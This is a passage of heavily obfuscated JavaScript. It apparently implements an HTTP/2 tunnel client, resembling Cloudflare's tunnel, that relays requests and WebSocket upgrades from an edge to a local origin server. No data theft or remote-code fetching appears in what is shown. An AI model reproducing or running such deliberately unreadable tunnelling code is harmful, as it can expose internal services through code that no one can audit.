        if (b['NQeKR'](this[iJ(0x9ba)], 0x0) && b[iJ(0x1072)](this[iJ(0xd50)][iJ(0x951)](a) ?? 0xffff, 0x0))
            return Promise[iJ(0x7b6)]();
        return new Promise(c => {
            const iK = iJ;
            this[iK(0xdb2)][iK(0x685)]({
                'streamId': a,
                'resolve': c
            });
        });
    }
    [a0dc(0xbdd)]() {
        const iL = a0dc, a = {
                'ScNor': function (c, d) {
                    return c > d;
                }
            }, b = [];
        for (const c of this[iL(0xdb2)]) {
            const d = this[iL(0xd50)][iL(0x951)](c[iL(0x50e)]) ?? 0xffff;
            this['connectionWindow'] > 0x0 && a[iL(0xd44)](d, 0x0) ? c[iL(0x7b6)]() : b['push'](c);
        }
        this['windowWaiters'] = b;
    }
    [a0dc(0x871)]() {
        const iM = a0dc;
        for (const a of this[iM(0xdb2)]) {
            a[iM(0x7b6)]();
        }
        this['windowWaiters'] = [];
    }
    async ['sendData'](a, b, c = ![]) {
        const iN = a0dc, d = {
                'KSuET': function (h, i) {
                    return h - i;
                },
                'SgKnJ': function (h, i) {
                    return h + i;
                },
                'GLWGX': function (h, i) {
                    return h + i;
                },
                'viYtt': function (h, i) {
                    return h < i;
                }
            }, f = b[iN(0x77b)];
        let g = 0x0;
        do {
            await this[iN(0xb25)](a);
            if (this['stopped'])
                return;
            const h = this[iN(0xd50)]['get'](a) ?? 0xffff, i = Math[iN(0x640)](d[iN(0x2ec)](f, g), this[iN(0x9ba)], h, this['peerMaxFrame']), j = c && d['SgKnJ'](g, i) >= f ? 0x1 : 0x0, k = b[iN(0x1b8)](g, d[iN(0x1ce)](g, i));
            this[iN(0x9ba)] -= i, this[iN(0xd50)][iN(0xaca)](a, h - i), this['sendFrame'](0x0, j, a, k), g += i;
        } while (d[iN(0x9d0)](g, f));
    }
    [a0dc(0x618)](a, b) {
        const iO = a0dc, c = {
                'qxMoF': function (d, f) {
                    return d > f;
                },
                'DfSpq': function (d, f) {
                    return d & f;
                }
            };
        if (c[iO(0xe7)](b, 0x0)) {
            const d = Buffer[iO(0xd72)](0x4);
            d[iO(0x62e)](c[iO(0x7d6)](b, 0x7fffffff), 0x0), this[iO(0x3d1)](0x8, 0x0, a, d);
        }
    }
    async [a0dc(0x805)]() {
        const iP = a0dc, a = {
                'veGcE': function (i, j) {
                    return i & j;
                }
            }, b = await this[iP(0x96e)]['readExact'](0x9), c = b[iP(0x702)](0x0, 0x3), d = b[0x3], f = b[0x4], g = a['veGcE'](b[iP(0x8eb)](0x5), 0x7fffffff), h = await this[iP(0x96e)][iP(0xce3)](c);
        return [
            d,
            f,
            g,
            h
        ];
    }
    async ['readHeaders'](a, b, c) {
        const iQ = a0dc, d = {
                'cdnWi': function (g, h) {
                    return g & h;
                },
                'jAwJO': function (g, h) {
                    return g - h;
                },
                'tcDNR': function (g, h) {
                    return g !== h;
                },
                'BWGBs': iQ(0xe30)
            };
        if (d[iQ(0xde1)](a, 0x8)) {
            const g = c[0x0];
            c = c[iQ(0x1b8)](0x1);
            if (g > c[iQ(0x77b)])
                throw new Error(iQ(0x1be));
            c = g ? c[iQ(0x1b8)](0x0, d[iQ(0x6ea)](c[iQ(0x77b)], g)) : c;
        }
        a & 0x20 && (c = c[iQ(0x1b8)](0x5));
        const f = [c];
        while (!(a & 0x4)) {
            const h = await this[iQ(0x805)]();
            if (d[iQ(0x6dc)](h[0x0], 0x9) || d[iQ(0x6dc)](h[0x2], b))
                throw new Error(d['BWGBs']);
            f['push'](h[0x3]), a = h[0x1];
        }
        return this['decoder'][iQ(0xf67)](Buffer[iQ(0x10da)](f));
    }
    [a0dc(0x1112)](a) {
        const iR = a0dc, b = {
                'IjbKE': function (c, d) {
                    return c !== d;
                },
                'CMPDM': ':status',
                'JDpON': '200'
            };
        if (b[iR(0xfe6)](this[iR(0xb95)], null))
            return;
        this[iR(0xb95)] = new a0bD(this, a, this['log']), this[iR(0x8ff)](a, [[
                b[iR(0x109)],
                b[iR(0x1c5)]
            ]]), this[iR(0xb95)]['start'](this[iR(0x25d)], this[iR(0xf70)], this[iR(0xc85)], this['connIndex']);
    }
    [a0dc(0x4fc)](a, b) {
        const iS = a0dc, c = {
                'mOrDH': function (g, h, i) {
                    return g(h, i);
                },
                'OWcon': iS(0x458),
                'FQlIJ': '200',
                'RwYBN': iS(0x769),
                'wBvLM': iS(0xdda),
                'WhnLW': 'content-length',
                'MqRrP': function (g, h) {
                    return g(h);
                }
            };
        let d = 0x0;
        try {
            const g = JSON[iS(0x29e)](b['length'] ? b[iS(0x1165)]('utf8') : '{}'), h = c['mOrDH'](parseInt, g[iS(0x315)], 0xa);
            !Number[iS(0x39e)](h) && (d = h);
        } catch (i) {
        }
        const f = Buffer['from'](JSON[iS(0xe5f)]({ 'latestAppliedVersion': d }));
        this[iS(0x8ff)](a, [
            [
                c['OWcon'],
                c[iS(0xb51)]
            ],
            [
                c[iS(0xd34)],
                c['wBvLM']
            ],
            [
                c[iS(0x10fa)],
                c[iS(0xbca)](String, f[iS(0x77b)])
            ]
        ]), this[iS(0xe19)](a, f, !![]);
    }
    [a0dc(0x411)](a, b) {
        const iT = a0dc, c = {
                'CiglB': '3|4|0|1|2',
                'SQpsw': function (g, h) {
                    return g === h;
                },
                'Jpnlk': iT(0x19d)
            }, d = c[iT(0x993)]['split']('|');
        let f = 0x0;
        while (!![]) {
            switch (d[f++]) {
            case '0':
                if (b['finished'])
                    return;
                continue;
            case '1':
                b[iT(0x10c)] = !![];
                continue;
            case '2':
                this[iT(0x771)](a, b)['catch'](() => {
                });
                continue;
            case '3':
                if (c[iT(0xf07)](b['upgrade'], c[iT(0x1012)])) {
                    this[iT(0x4fc)](a, Buffer[iT(0x10da)](b[iT(0xcf6)]));
                    return;
                }
                continue;
            case '4':
                if (b[iT(0x9ec)])
                    return;
                continue;
            }
            break;
        }
    }
    async [a0dc(0x771)](a, b) {
        const iU = a0dc, c = {
                'XscMZ': iU(0xedf),
                'qbPAT': iU(0x841),
                'HqlPW': function (d, f) {
                    return d === f;
                },
                'nCaZK': iU(0x349),
                'kunHH': function (d, f) {
                    return d === f;
                },
                'TlJMi': iU(0x92d),
                'Rcefo': iU(0x554),
                'iomMN': function (d, f) {
                    return d(f);
                },
                'DeZVq': iU(0x769),
                'duIiE': function (d, f) {
                    return d === f;
                },
                'EBckQ': iU(0x81b),
                'DmkHN': iU(0xcb1),
                'bmilT': iU(0xa74),
                'EJtTo': function (d, f) {
                    return d + f;
                },
                'xJOED': function (d, f) {
                    return d + f;
                },
                'KaBNI': iU(0x458)
            };
        try {
            const d = await a0bG(this['origin'], b[iU(0xbf0)], b[iU(0xd60)], b[iU(0x8d)], Buffer[iU(0x10da)](b[iU(0xcf6)])), f = [], g = [];
            for (const [k, l] of d[iU(0x8d)]) {
                const m = k[iU(0x9f4)]();
                m === 'content-length' && g[iU(0x685)]([
                    m,
                    l
                ]);
                const n = m[iU(0x1071)](c[iU(0x289)]) || m[iU(0x1071)](iU(0xe22)) || m[iU(0x1071)](c[iU(0xce4)]) || m[iU(0x1071)](':');
                (!n || c[iU(0xbd)](m, c['nCaZK']) || c[iU(0x7e7)](m, c[iU(0xddf)]) || c[iU(0xbd)](m, c[iU(0x611)])) && f['push']([
                    m,
                    l
                ]);
            }
            if (!f[iU(0xc84)](([o]) => o === iU(0x769))) {
                const o = c[iU(0xb96)](a0bv, b['path']);
                o && f[iU(0x685)]([
                    c[iU(0x320)],
                    o
                ]);
            }
            const h = c['iomMN'](a0bz, f), i = c[iU(0x958)](d[iU(0xe84)], 0x65) ? 0xc8 : d[iU(0xe84)], j = [
                    [
                        iU(0x458),
                        c[iU(0xb96)](String, i)
                    ],
                    ...g,
                    [
                        c['EBckQ'],
                        h
                    ],
                    [
                        c[iU(0x522)],
                        c['bmilT']
                    ]
                ];
            this[iU(0x8ff)](a, j);
            for await (const p of d[iU(0xcf6)]) {
                await this['sendData'](a, p, ![]);
            }
            await this[iU(0xe19)](a, Buffer[iU(0xd72)](0x0), !![]);
        } catch (q) {
            this[iU(0x340)][iU(0x113d)](c[iU(0x1035)](c[iU(0x1035)](c[iU(0x400)](iU(0xc80), a), iU(0x24b)), q));
            try {
                this[iU(0x8ff)](a, [[
                        c[iU(0xce9)],
                        iU(0x32f)
                    ]], !![]);
            } catch (r) {
            }
        }
    }
    async [a0dc(0x644)]() {
        const iV = a0dc, a = {
                'bVnGT': iV(0x3f5),
                'caBYe': 'edge\x20did\x20not\x20send\x20the\x20HTTP/2\x20client\x20preface',
                'UTIPR': function (d, f) {
                    return d + f;
                },
                'nbYQy': function (d, f) {
                    return d & f;
                },
                'picnh': function (d, f) {
                    return d % f;
                },
                'TDKxn': 'invalid\x20SETTINGS\x20payload',
                'hEyaS': function (d, f) {
                    return d + f;
                },
                'QcNaC': function (d, f) {
                    return d === f;
                },
                'TZeDS': function (d, f) {
                    return d - f;
                },
                'HQfsd': function (d, f) {
                    return d >= f;
                },
                'jBpBA': function (d, f) {
                    return d <= f;
                },
                'nVlwz': function (d, f) {
                    return d === f;
                },
                'AcUuc': function (d, f) {
                    return d & f;
                },
                'WUdtt': function (d, f) {
                    return d === f;
                },
                'fAGXi': function (d, f) {
                    return d !== f;
                },
                'KUPMN': function (d, f) {
                    return d & f;
                },
                'LJWOT': function (d, f) {
                    return d + f;
                }
            }, b = await this[iV(0x96e)][iV(0xce3)](0x18);
        if (!b[iV(0x587)](Buffer[iV(0x877)](a['bVnGT'])))
            throw new Error(a[iV(0x525)]);
        const c = Buffer['alloc'](0x6);
        c[iV(0x945)](0x3, 0x0), c[iV(0x62e)](0x64, 0x2), this['sendFrame'](0x4, 0x0, 0x0, c);
        this[iV(0xf9f)] && !this[iV(0xbe)][iV(0x365)] && (process[iV(0x63a)][iV(0x438)](a['UTIPR'](this[iV(0x1026)], '\x0a')), this[iV(0xbe)]['printed'] = !![]);
        try {
            while (!this[iV(0x68a)]) {
                const [d, f, g, h] = await this[iV(0x805)]();
                if (d === 0x4) {
                    if (!a[iV(0xd69)](f, 0x1)) {
                        if (a[iV(0x10e8)](h[iV(0x77b)], 0x6))
                            throw new Error(a[iV(0xb5c)]);
                        for (let i = 0x0; i < h['length']; i += 0x6) {
                            const j = h['readUInt16BE'](i), k = h[iV(0x8eb)](a[iV(0x687)](i, 0x2));
                            if (a[iV(0x2bc)](j, 0x4)) {
                                const l = a['TZeDS'](k, 0xffff);
                                for (const m of this[iV(0xd50)][iV(0xbfb)]()) {
                                    this['streamWindows'][iV(0xaca)](m, Math[iV(0xab7)](0x0, a[iV(0x2a6)](this[iV(0xd50)][iV(0x951)](m), l)));
                                }
                            } else
                                a[iV(0x2bc)](j, 0x5) && a[iV(0xcb7)](k, 0x4000) && a[iV(0xd0)](k, 0xffffff) && (this[iV(0x3ec)] = k);
                        }
                        this['sendFrame'](0x4, 0x1, 0x0);
                    }
                    continue;
                }
                if (a['nVlwz'](d, 0x6)) {
                    !a[iV(0x2b7)](f, 0x1) && this['sendFrame'](0x6, 0x1, 0x0, h);
                    continue;
                }
                if (a['WUdtt'](d, 0x8)) {
                    if (a[iV(0x88d)](h[iV(0x77b)], 0x4))
                        continue;
                    const n = a['KUPMN'](h[iV(0x8eb)](0x0), 0x7fffffff);
                    g === 0x0 ? this['connectionWindow'] += n : this['streamWindows'][iV(0xaca)](g, a[iV(0xff2)](this[iV(0xd50)][iV(0x951)](g) ?? 0xffff, n));
                    this[iV(0xbdd)]();
                    continue;
                }
                if (d === 0x3) {
                    this[iV(0x6f2)][iV(0x7b1)](g);
                    continue;
                }
                if (d === 0x7)
                    break;
                if (a[iV(0x77a)](d, 0x1)) {
                    const o = await this[iV(0xb89)](f, g, h);
                    !this[iV(0xd50)][iV(0x3db)](g) && this[iV(0xd50)]['set'](g, 0xffff);
                    this[iV(0xf21)](g, f, o);
                    continue;
                }
                if (a['QcNaC'](d, 0x0)) {
                    this['handleData'](g, f, h);
                    continue;
                }
            }
        } finally {
            this[iV(0x68a)] = !![], this[iV(0x871)]();
            for (const p of this[iV(0x6f2)][iV(0x57b)]()) {
                p[iV(0x2e9)] && p[iV(0x2e9)][iV(0xc46)]();
            }
            try {
                this['sock'][iV(0x1df)]();
            } catch (q) {
            }
        }
    }
    ['handleHeaders'](a, b, c) {
        const iW = a0dc, d = {
                'YIzZv': function (i, j) {
                    return i === j;
                },
                'veKqB': function (i, j) {
                    return i & j;
                },
                'AxXIc': iW(0x1a2),
                'XfzxN': iW(0x9ae),
                'FKuut': ':path',
                'arAvJ': ':authority',
                'ZLvyB': iW(0x9ec),
                'VrOaz': iW(0xb3f),
                'aNZEQ': function (i, j) {
                    return i(j);
                },
                'CBuzx': function (i, j) {
                    return i & j;
                }
            }, f = {};
        for (const [i, j] of c) {
            i[iW(0x1071)](':') ? f[i] = j : f[i[iW(0x9f4)]()] = j;
        }
        const g = (f[a0b4] || '')[iW(0xa4d)]()[iW(0x9f4)]();
        if (d[iW(0x822)](g, a0b5)) {
            this[iW(0x1112)](a);
            d[iW(0x79e)](b, 0x1) && (this[iW(0xb95)]['finished'] = !![]);
            return;
        }
        const h = {
            'method': f[d[iW(0xa2e)]] || d[iW(0x72d)],
            'path': f[d[iW(0x793)]] || '/',
            'authority': f[d[iW(0x724)]] || '',
            'headers': c[iW(0x111e)](([k]) => !k[iW(0x1071)](':')),
            'body': [],
            'upgrade': g,
            'websocket': g === d[iW(0xb37)] || d[iW(0x822)]((f[d[iW(0x9d7)]] || '')[iW(0x9f4)](), d['ZLvyB']),
            'ended': d[iW(0x86e)](Boolean, d[iW(0x38d)](b, 0x1)),
            'finished': ![]
        };
        this[iW(0x6f2)]['set'](a, h);
        if (h[iW(0x9ec)])
            h[iW(0x2e9)] = new a0bC(this, a, h, this['origin'], this[iW(0x340)]), h[iW(0x2e9)][iW(0xed8)]();
        else
            h[iW(0xe33)] && this[iW(0x411)](a, h);
    }
    ['handleData'](a, b, c) {
        const iX = a0dc, d = {
                'IiojG': function (g, h) {
                    return g !== h;
                },
                'sBZNo': function (g, h) {
                    return g === h;
                },
                'RvWKI': function (g, h) {
                    return g !== h;
                },
                'MUEiq': function (g, h) {
                    return g(h);
                },
                'rcBhK': function (g, h) {
                    return g & h;
                }
            };
        this[iX(0x618)](0x0, c['length']), this[iX(0x618)](a, c[iX(0x77b)]);
        if (d[iX(0x60f)](this[iX(0xb95)], null) && this[iX(0xb95)]['streamId'] === a) {
            this[iX(0xb95)][iX(0x3ca)](c);
            b & 0x1 && (this['control'][iX(0x10c)] = !![]);
            return;
        }
        const f = this[iX(0x6f2)][iX(0x951)](a);
        if (d[iX(0x7ae)](f, undefined))
            return;
        if (d['RvWKI'](f[iX(0x2e9)], undefined)) {
            f[iX(0x2e9)][iX(0x3ca)](c, d['MUEiq'](Boolean, d[iX(0x378)](b, 0x1)));
            return;
        }
        c['length'] && f[iX(0xcf6)][iX(0x685)](c), b & 0x1 && (f[iX(0xe33)] = !![], this[iX(0x411)](a, f));
    }
}
class a0bC {
    constructor(a, b, c, d, f) {
        const iY = a0dc;
        this['connection'] = a, this[iY(0x50e)] = b, this[iY(0x5c7)] = c, this[iY(0xaed)] = d, this['log'] = f, this[iY(0x10ed)] = [], this[iY(0xa93)] = [], this[iY(0x68a)] = ![], this[iY(0x612)] = null;
    }
    [a0dc(0xed8)]() {
        const iZ = a0dc;
        this['run']()[iZ(0x3e6)](() => {
        });
    }
    ['feed'](a, b = ![]) {
        const j0 = a0dc;
        a[j0(0x77b)] && this[j0(0x10ed)][j0(0x685)](a), b && this[j0(0x10ed)][j0(0x685)](null), this[j0(0x9ee)]();
    }
    [a0dc(0xc46)]() {
        const j1 = a0dc;
        if (this[j1(0x68a)])
            return;
        this[j1(0x68a)] = !![], this[j1(0x9ee)]();
        if (this[j1(0x612)] !== null)
            try {
                this[j1(0x612)][j1(0x1df)]();
            } catch (a) {
            }
    }
    [a0dc(0x9ee)]() {
        const j2 = a0dc, a = {
                'dwEKY': function (b) {
                    return b();
                }
            };
        for (const b of this[j2(0xa93)]) {
            a['dwEKY'](b);
        }
        this[j2(0xa93)] = [];
    }
    async [a0dc(0x91d)]() {
        const j3 = a0dc;
        while (!this[j3(0x68a)]) {
            if (this[j3(0x10ed)]['length'])
                return this[j3(0x10ed)]['shift']();
            await new Promise(a => this[j3(0xa93)]['push'](a));
        }
        return null;
    }
    async [a0dc(0x644)]() {
        const j4 = a0dc, a = {
                'Qfeul': function (b, c) {
                    return b(c);
                },
                'VrZAo': function (b, c) {
                    return b === c;
                },
                'GAenW': j4(0xceb),
                'ydhYr': j4(0xedf),
                'MGCXq': j4(0xe22),
                'IfRjH': j4(0x349),
                'ndZFT': function (b, c) {
                    return b === c;
                },
                'rGeOW': 'upgrade',
                'PAwYP': j4(0x458),
                'lchNR': function (b, c) {
                    return b(c);
                },
                'FoMOJ': 'cf-cloudflared-response-headers',
                'ZsuHo': j4(0xcb1),
                'QtRnf': '{\x22src\x22:\x22origin\x22,\x22flow_rate_limited\x22:false}',
                'EIDRt': function (b, c) {
                    return b + c;
                },
                'rwqTK': function (b, c) {
                    return b + c;
                },
                'jDlzh': j4(0xf60),
                'WgZyA': '\x20failed:\x20',
                'EysKh': '502'
            };
        try {
            this['sock'] = await a0bE(this['origin']), this['sendHandshake']();
            const b = await a[j4(0xd95)](a0bH, this[j4(0x612)]), c = [], d = [];
            for (const [i, j] of b[j4(0x8d)]) {
                const k = i['toLowerCase']();
                a[j4(0x617)](k, a[j4(0x70e)]) && d[j4(0x685)]([
                    k,
                    j
                ]);
                const l = k[j4(0x1071)](a[j4(0x6d2)]) || k[j4(0x1071)](a[j4(0xce5)]) || k[j4(0x1071)]('cf-proxy-') || k[j4(0x1071)](':');
                (!l || a[j4(0x617)](k, a['IfRjH']) || a[j4(0xf3b)](k, a[j4(0x3a2)]) || a[j4(0xf3b)](k, j4(0x554))) && c[j4(0x685)]([
                    k,
                    j
                ]);
            }
            const f = a[j4(0xd95)](a0bz, c), g = a[j4(0xf3b)](b['status'], 0x65) ? 0xc8 : b['status'], h = [
                    [
                        a[j4(0x8e2)],
                        a[j4(0xb4e)](String, g)
                    ],
                    ...d,
                    [
                        a[j4(0x742)],
                        f
                    ],
                    [
                        a[j4(0xd99)],
                        a[j4(0x299)]
                    ]
                ];
            this['connection'][j4(0x8ff)](this['streamId'], h), this[j4(0xbd8)]()[j4(0x3e6)](() => {
            }), await this[j4(0x61b)](b[j4(0xd18)]);
        } catch (m) {
            this[j4(0x340)][j4(0x113d)](a[j4(0x11a6)](a[j4(0x6a6)](a[j4(0x11a6)](a['jDlzh'], this[j4(0x50e)]), a['WgZyA']), m));
            try {
                this[j4(0x349)][j4(0x8ff)](this[j4(0x50e)], [[
                        a[j4(0x8e2)],
                        a[j4(0xc8b)]
                    ]], !![]);
            } catch (n) {
            }
        } finally {
            this['stop']();
        }
    }
    async ['pumpOrigin'](a) {
        const j5 = a0dc;
        a[j5(0x77b)] && await this[j5(0x349)][j5(0xe19)](this[j5(0x50e)], a, ![]);
        for await (const b of this['sock']) {
            if (this[j5(0x68a)])
                break;
            await this[j5(0x349)][j5(0xe19)](this[j5(0x50e)], b, ![]);
        }
        !this[j5(0x68a)] && await this[j5(0x349)][j5(0xe19)](this[j5(0x50e)], Buffer[j5(0xd72)](0x0), !![]);
    }
    async [a0dc(0xbd8)]() {
        const j6 = a0dc, a = {
                'ualEl': function (b, c) {
                    return b === c;
                }
            };
        while (!this[j6(0x68a)]) {
            const b = await this[j6(0x91d)]();
            if (a[j6(0x123)](b, null))
                return;
            try {
                this['sock'][j6(0x438)](b);
            } catch (c) {
                this[j6(0x68a)] = !![];
                return;
            }
        }
    }
    [a0dc(0xcab)]() {
        const j7 = a0dc, a = {
                'ELahg': function (i, j) {
                    return i + j;
                },
                'btrNH': j7(0x114),
                'ghnFA': j7(0x3c8),
                'NTHDC': function (i, j) {
                    return i === j;
                },
                'EeTVg': j7(0x995),
                'Ajhoz': j7(0xceb),
                'NzHWi': function (i, j) {
                    return i === j;
                },
                'ehqfZ': j7(0x51b),
                'ShciV': j7(0x950),
                'rYyZe': 'sec-websocket-version',
                'OpmTX': function (i, j) {
                    return i === j;
                },
                'DXeHc': j7(0xaed),
                'oUKZl': function (i, j) {
                    return i + j;
                },
                'pyXEi': function (i, j) {
                    return i + j;
                },
                'MQvVM': 'Sec-WebSocket-Key:\x20',
                'yuAiH': j7(0x75c),
                'ZVPYX': j7(0xbc7),
                'fZKOB': j7(0x67c),
                'IJVMH': 'latin1'
            }, b = new URL(this['origin']), c = this[j7(0x5c7)][j7(0xd60)][j7(0x1071)]('/') ? this[j7(0x5c7)]['path'] : a[j7(0xb55)]('/', this[j7(0x5c7)][j7(0xd60)]), d = [a[j7(0xb55)](a['ELahg'](a['btrNH'], c), a['ghnFA'])];
        let f = ![], g = ![], h = ![];
        for (const [i, j] of this[j7(0x5c7)]['headers']) {
            const k = i[j7(0x9f4)]();
            if (a[j7(0x285)](k, a[j7(0x1154)]) || a['NTHDC'](k, 'connection') || a['NTHDC'](k, j7(0x92d)) || a[j7(0x285)](k, a[j7(0xcb3)]) || a[j7(0x8c0)](k, a['ehqfZ']))
                continue;
            if (k === a[j7(0xbe8)])
                f = !![];
            else {
                if (a['NzHWi'](k, a[j7(0xe2a)]))
                    g = !![];
                else
                    a[j7(0x344)](k, a[j7(0x499)]) && (h = !![]);
            }
            d[j7(0x685)](a[j7(0xb55)](a[j7(0xb55)](i, ':\x20'), j));
        }
        d[j7(0x685)](a[j7(0x4df)](j7(0x3c9), b[j7(0x995)])), !h && this[j7(0x5c7)][j7(0x178)] && d['push'](a[j7(0x4df)](j7(0xb32), this[j7(0x5c7)][j7(0x178)])), !f && d[j7(0x685)](a[j7(0xf49)](a[j7(0x1db)], a0k[j7(0x28f)](0x10)['toString'](j7(0xc23)))), !g && d[j7(0x685)](a['yuAiH']), d['push'](a[j7(0x1128)]), d[j7(0x685)](j7(0xfb9)), this[j7(0x612)]['write'](Buffer[j7(0x877)](d['join']('\x0d\x0a') + a[j7(0xdcc)], a[j7(0x21e)]));
    }
}
class a0bD {
    constructor(a, b, c, d = {}) {
        const j8 = a0dc, f = {
                'qeMJF': j8(0xcfb),
                'dLkQN': function (i, j) {
                    return i === j;
                }
            }, g = f[j8(0x547)][j8(0x136)]('|');
        let h = 0x0;
        while (!![]) {
            switch (g[h++]) {
            case '0':
                this[j8(0xce1)] = Buffer[j8(0xd72)](0x0);
                continue;
            case '1':
                this[j8(0x10c)] = ![];
                continue;
            case '2':
                this[j8(0x340)] = c;
                continue;
            case '3':
                this['streamId'] = b;
                continue;
            case '4':
                this[j8(0xe29)] = f[j8(0xd2f)](d[j8(0xba0)], !![]);
                continue;
            case '5':
                this[j8(0x349)] = a;
                continue;
            }
            break;
        }
    }
    [a0dc(0xed8)](a, b, c, d) {
        const j9 = a0dc, f = {
                'STTIC': function (g, h) {
                    return g(h);
                }
            };
        this[j9(0x349)][j9(0xe19)](this[j9(0x50e)], f[j9(0x1009)](a0bk, 0x0), ![]), this['connection'][j9(0xe19)](this[j9(0x50e)], a0bl(0x1, 0x0, a, b, c, d), ![]);
    }
    [a0dc(0x3ca)](a) {
        const ja = a0dc, b = {
                'sIIna': function (f, g) {
                    return f(g);
                },
                'pfWdj': ja(0x382),
                'wnwXR': ja(0x10bd),
                'yjxne': ja(0x11a0),
                'nlAnq': ja(0x169),
                'QQtkz': function (f, g) {
                    return f + g;
                },
                'jTIGE': ja(0x93c)
            };
        this[ja(0xce1)] = this['buffer'][ja(0x77b)] ? Buffer['concat']([
            this[ja(0xce1)],
            a
        ]) : a;
        let c, d;
        [c, d] = a0bm(this[ja(0xce1)]), this[ja(0xce1)] = d;
        for (const f of c) {
            try {
                const g = b[ja(0xf65)](a0br, f);
                if (g[ja(0xf5f)])
                    continue;
                g['ok'] ? (this['log'][ja(0xc59)](b[ja(0xa3f)] + (g['location'] || b[ja(0x592)])), this[ja(0x349)]['registered'] = !![]) : (this[ja(0x340)][ja(0x113d)](b[ja(0xbce)] + (g[ja(0x384)] || b['nlAnq'])), this[ja(0x349)][ja(0x105f)] = !![], this[ja(0x349)][ja(0x68a)] = !![]);
            } catch (h) {
                this[ja(0x340)][ja(0x16d)](b[ja(0xbbd)](b[ja(0x109a)], h));
            }
        }
    }
}
function a0bE(a) {
    const jb = a0dc, b = {
            'ZAsLj': jb(0x1143),
            'dMmqF': jb(0x384),
            'GdULv': function (c, d) {
                return c(d);
            },
            'IiPNI': 'origin\x20must\x20be\x20an\x20http://\x20or\x20https://\x20URL',
            'iFQMP': jb(0x2fc),
            'Ypjay': 'https:',
            'BoKtM': function (c, d) {
                return c(d);
            },
            'syeHa': function (c, d) {
                return c === d;
            },
            'qUESt': jb(0x342)
        };
    return new Promise((c, d) => {
        const jc = jb;
        let f;
        try {
            f = new URL(a);
        } catch (m) {
            d(new Error(b[jc(0x994)]));
            return;
        }
        if (![
                b[jc(0xb18)],
                b[jc(0xb9e)]
            ][jc(0xc15)](f[jc(0x7e4)]) || !f[jc(0xe37)]) {
            b[jc(0x1173)](d, new Error('origin\x20must\x20be\x20an\x20http://\x20or\x20https://\x20URL'));
            return;
        }
        const g = b[jc(0xf3c)](f[jc(0x7e4)], b[jc(0xb9e)]), h = f[jc(0xcec)] || (g ? 0x1bb : 0x50), i = a0i[jc(0x342)]({
                'host': f[jc(0xe37)],
                'port': h
            });
        let j = ![];
        const k = (n, o) => {
                const jd = jc, p = b[jd(0x1123)][jd(0x136)]('|');
                let q = 0x0;
                while (!![]) {
                    switch (p[q++]) {
                    case '0':
                        j = !![];
                        continue;
                    case '1':
                        i[jd(0x99d)](b[jd(0x497)], l);
                        continue;
                    case '2':
                        b[jd(0x584)](n, o);
                        continue;
                    case '3':
                        i[jd(0x96f)](0x0);
                        continue;
                    case '4':
                        if (j)
                            return;
                        continue;
                    }
                    break;
                }
            }, l = n => {
                !j && k(d, n);
            };
        i['on'](jc(0x384), l), i[jc(0x96f)](0x7530, () => i[jc(0x1df)](new Error(jc(0xf61)))), i['on'](b[jc(0x1031)], () => {
            const je = jc, n = {
                    'cYODV': function (p, q, r) {
                        return p(q, r);
                    }
                };
            if (!g) {
                k(c, i);
                return;
            }
            const o = a0j[je(0x342)]({
                'socket': i,
                'servername': f[je(0xe37)]
            });
            o['on'](b[je(0x497)], p => {
                const jf = je;
                !j && n[jf(0x116e)](k, d, p);
            }), o['on'](je(0x6a8), () => {
                k(c, o);
            });
        });
    });
}
function a0bF(a) {
    const jg = a0dc, b = {
            'VsiBm': function (d, f) {
                return d < f;
            }
        }, c = [];
    for (let d = 0x0; b['VsiBm'](d, a[jg(0x8af)][jg(0x77b)]); d += 0x2) {
        c[jg(0x685)]([
            a[jg(0x8af)][d],
            a['rawHeaders'][d + 0x1]
        ]);
    }
    return c;
}
function a0bG(a, b, c, d, f) {
    const jh = a0dc, g = {
            'UXUfw': function (h, i) {
                return h(i);
            },
            'KrAiR': function (h, i) {
                return h(i);
            },
            'eNcWi': jh(0xa88),
            'CcyHh': jh(0xdbc),
            'kyQAT': function (h, i) {
                return h === i;
            },
            'OLutB': jh(0x349),
            'QarKj': function (h, i) {
                return h === i;
            },
            'PZkZS': 'transfer-encoding',
            'nBuwt': function (h, i) {
                return h === i;
            },
            'dIpwd': jh(0x390),
            'CGpGD': function (h, i) {
                return h + i;
            },
            'VWapN': 'error'
        };
    return new Promise((h, i) => {
        const jk = jh, j = {
                'Jquan': function (r, s) {
                    const ji = a0b;
                    return g[ji(0x1ec)](r, s);
                },
                'Ktefa': function (r, s) {
                    const jj = a0b;
                    return g[jj(0x1ec)](r, s);
                }
            };
        let k;
        try {
            k = new URL(a);
        } catch (r) {
            g[jk(0x9f5)](i, new Error(g['eNcWi']));
            return;
        }
        if (![
                jk(0x2fc),
                g['CcyHh']
            ][jk(0xc15)](k['protocol']) || !k[jk(0xe37)]) {
            g[jk(0x9f5)](i, new Error(g[jk(0x9e3)]));
            return;
        }
        const l = g[jk(0x8df)](k[jk(0x7e4)], g[jk(0xb4)]), m = k[jk(0xcec)] || (l ? 0x1bb : 0x50), n = {};
        for (const [s, t] of d) {
            const u = s['toLowerCase']();
            if (u === 'host' || u === g[jk(0x69f)] || g['QarKj'](u, g[jk(0x241)]) || g['nBuwt'](u, 'content-length'))
                continue;
            n[s] = t;
        }
        n['Host'] = k[jk(0x995)];
        f[jk(0x77b)] && (n[g[jk(0x98b)]] = String(f['length']));
        const o = c[jk(0x1071)]('/') ? c : g[jk(0x47c)]('/', c), p = l ? a0h : a0g, q = p[jk(0x5c7)]({
                'hostname': k[jk(0xe37)],
                'port': m,
                'path': o,
                'method': b,
                'headers': n,
                'timeout': 0x7530
            }, v => {
                const jl = jk;
                j[jl(0xcf8)](h, {
                    'status': v[jl(0x52a)],
                    'headers': j[jl(0xcf4)](a0bF, v),
                    'body': v
                });
            });
        q['on'](g[jk(0xcda)], v => i(v)), q[jk(0x199)](f[jk(0x77b)] ? f : undefined);
    });
}
function a0bH(a) {
    const jm = a0dc, b = {
            'vVQfT': function (c) {
                return c();
            },
            'PHLld': function (c, d) {
                return c(d);
            },
            'zaMGK': jm(0xb72),
            'rHtaT': 'error',
            'WROnn': jm(0x23b),
            'zwnKH': jm(0x67c),
            'dzBVI': function (c, d) {
                return c < d;
            },
            'OrDgL': function (c) {
                return c();
            },
            'JwtyK': function (c, d) {
                return c(d);
            },
            'yHqqH': jm(0x786),
            'noJoq': function (c, d) {
                return c < d;
            },
            'NRCOU': function (c, d) {
                return c > d;
            },
            'msjyK': function (c, d) {
                return c + d;
            },
            'EEdtO': function (c, d) {
                return c(d);
            },
            'uKYVY': jm(0x199)
        };
    return new Promise((c, d) => {
        const jn = jm, f = {
